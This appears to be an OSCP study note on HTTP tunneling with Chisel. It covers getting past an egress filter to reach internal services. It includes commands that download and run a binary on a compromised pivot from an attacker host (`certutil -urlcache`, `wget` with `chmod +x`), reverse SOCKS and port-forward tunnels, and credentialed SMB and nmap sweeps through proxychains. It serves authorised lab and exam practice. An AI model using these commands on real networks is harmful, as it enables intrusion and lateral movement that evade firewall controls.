# HTTP Tunneling

The pivot can only make **HTTP(S)** connections out — everything else is filtered by deep packet inspection — and you need to reach an internal service or open a SOCKS proxy.

## Goal

Carry a TCP tunnel inside HTTP, so traffic passes a firewall that allows only web traffic.

## How it works

Chisel is a single Go binary that runs as **server** or **client**, and tunnels TCP over HTTP using the SSH protocol for encryption.

```text
Kali (server)  ←── HTTP/WebSocket ──→  pivot (client)  ──→  internal network
```

> **Direction matters.** The pivot is the **client** because it is the one that can make outbound HTTP. Kali is the **server** because it must be reachable. This is the opposite of the usual "server on the target" instinct.

> One binary, two roles: the same `chisel` file is copied to the pivot and run with `client`.

## Transfer the binary

```shell
# on Kali
sudo cp $(which chisel) /var/www/html/
sudo systemctl start apache2
```

```powershell
# on a Windows pivot
certutil -urlcache -f http://<kali-ip>/chisel.exe c:/tools/chisel.exe
```

```shell
# on a Linux pivot
wget http://<kali-ip>/chisel -O /tmp/chisel && chmod +x /tmp/chisel
```

> Release binaries are `.gz` on GitHub: `gunzip chisel_*_linux_amd64.gz` before serving. The Windows build is already an `.exe`.

## Reverse SOCKS — the usual choice

The pivot opens a SOCKS proxy **on Kali**, and every connection exits through the pivot's network.

**On Kali:**

```shell
chisel server --port <port> --reverse
```

> `--reverse` is what allows the client to request `R:` remotes. Without it the client's `R:socks` is rejected.

**On the pivot:**

```shell
chisel client <kali-ip>:<port> R:socks
```

> `R:socks` listens on **`127.0.0.1:1080` on Kali** and terminates at the client's internal SOCKS proxy. Nothing listens on the pivot.

**On Kali:**

```shell
ss -ntplu | grep 1080
```

```shell
# /etc/proxychains4.conf
socks5 127.0.0.1 1080
```

```shell
proxychains nxc smb <internal-ip> -u <user> -p '<pass>'
proxychains nmap -sT -Pn -p 445 <internal-ip>
```

> The SOCKS proxy is on **Kali**, so proxychains points at `127.0.0.1`. `nmap` needs `-sT`: a SYN scan cannot traverse SOCKS.

## Reverse port forward — one port

When you need a single service, not a whole SOCKS proxy.

**On Kali:**

```shell
chisel server --port <port> --reverse
```

**On the pivot:**

```shell
chisel client <kali-ip>:<port> R:127.0.0.1:4455:<target-ip>:445
```

> Syntax: `R:<local-interface>:<local-port>:<remote-host>:<remote-port>`. Kali listens on `127.0.0.1:4455`; the connection is forwarded through the pivot to `<target-ip>:445`, resolved **from the pivot**.

```shell
chisel client <kali-ip>:<port> R:0.0.0.0:4455:<target-ip>:445
```

> `0.0.0.0` instead of `127.0.0.1` exposes the port to Kali's network. Use it only when another host must reach the tunnel.

**On Kali:**

```shell
smbclient -p 4455 -L //127.0.0.1/ -U '<user>%<pass>'
```

> Connect to `127.0.0.1:4455` on Kali.

## Forward SOCKS — when the server must proxy

The opposite direction: Kali's server exposes a SOCKS proxy, and the client is the exit node.

**On Kali:**

```shell
chisel server --port <port> --socks5
```

**On the pivot:**

```shell
chisel client <kali-ip>:<port> socks
```

> `socks` (no `R:`) listens on the **client's** `127.0.0.1:1080` and terminates at the **server's** internal SOCKS proxy. Rarely what you want on a pivot — the reverse form above is the usual one.

## SSH through the tunnel

Chisel has a native `stdio:` mode, cleaner than piping through `ncat`.

```shell
chisel client <kali-ip>:<port> stdio:<target-ip>:22
```

```shell
ssh -o ProxyCommand='chisel client <kali-ip>:<port> stdio:%h:%p' <user>@<target-ip>
```

> `%h` and `%p` are expanded by ssh to the host and port you typed. This gives SSH over HTTP without a SOCKS proxy.

```shell
ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p' <user>@<target-ip>
```

> The SOCKS variant, when you already have `R:socks` running. Needs `ncat` (from `nmap`) on Kali; plain `nc` uses `-X 5 -x 127.0.0.1:1080` instead.

## Useful options

```text
server --port <port>        HTTP listening port (default 8080)
server --reverse            allow R: remotes from clients
server --socks5             allow forward `socks` remotes
server --auth user:pass     require client authentication
server --keyfile <file>     fixed key, so the fingerprint is stable
client --fingerprint <fp>   pin the server key, prevents MITM
client --auth user:pass     authenticate to the server
client --keepalive 25s      keep the tunnel alive through proxies
client -v                   verbose, for a tunnel that will not come up
```

```shell
chisel server --port 8080 --reverse --auth user:pass
```

```shell
chisel client --auth user:pass <kali-ip>:8080 R:socks
```

> `--auth` on both sides stops anyone who finds your listener from using it. Worth it on an exam network.

## Debug

```shell
ss -ntplu | grep <port>
```

> Is the server listening on Kali? Is the SOCKS port up after the client connects?

```shell
sudo tcpdump -nvvvXi any tcp port <port>
```

> `any`, not `tun0`: the tunnel may not travel over the VPN interface. `tun0` is only correct when the pivot is reached through the VPN.

```shell
chisel client -v <kali-ip>:<port> R:socks
```

> `-v` on the client shows the handshake and the tunnel setup. The fastest way to see why a connection is refused.

## Common mistakes

```text
Server without --reverse        → client's R:socks is rejected
Client on Kali, server on pivot → backwards: the pivot must be the client
R:socks and expecting it on pivot → it listens on Kali's 127.0.0.1:1080
proxychains pointing at pivot   → the SOCKS proxy is on Kali
nmap -sS over proxychains       → SYN scan cannot traverse SOCKS, use -sT
tcpdump -i tun0                 → wrong interface, use any
Serving the .gz release as-is   → gunzip first, or the pivot gets a compressed file
No --fingerprint                → no protection against a rogue server
Port 8080 already in use        → pick another with --port
```

## Next

| Finding | Go to |
| --- | --- |
| SOCKS proxy on Kali | `proxychains <command>` against the internal IPs |
| One port forwarded | connect to `127.0.0.1:<local-port>` |
| DNS only egress | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling\|DNS Tunneling]] |
| Need a full subnet, no proxychains | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |
| SSH available on the pivot | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling\|SSH Tunneling]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Chisel|Chisel]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Proxychains|Proxychains]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/DNS Tunneling|DNS Tunneling]]

## Seen in

- **WEB02** (Challenge Lab 1 - MedTech) — `chisel.exe` transferred with `certutil`, then `proxychains nxc smb` across `172.16.128.10-14` and `172.16.128.82-83`. [[OSCP/Challange Labs/Challange 1 - MedTech/Information Gathering/External/192.168.X.121 WEB02/Tunneling|Tunneling]]

## References

- https://github.com/jpillora/chisel
- https://github.com/jpillora/chisel/releases
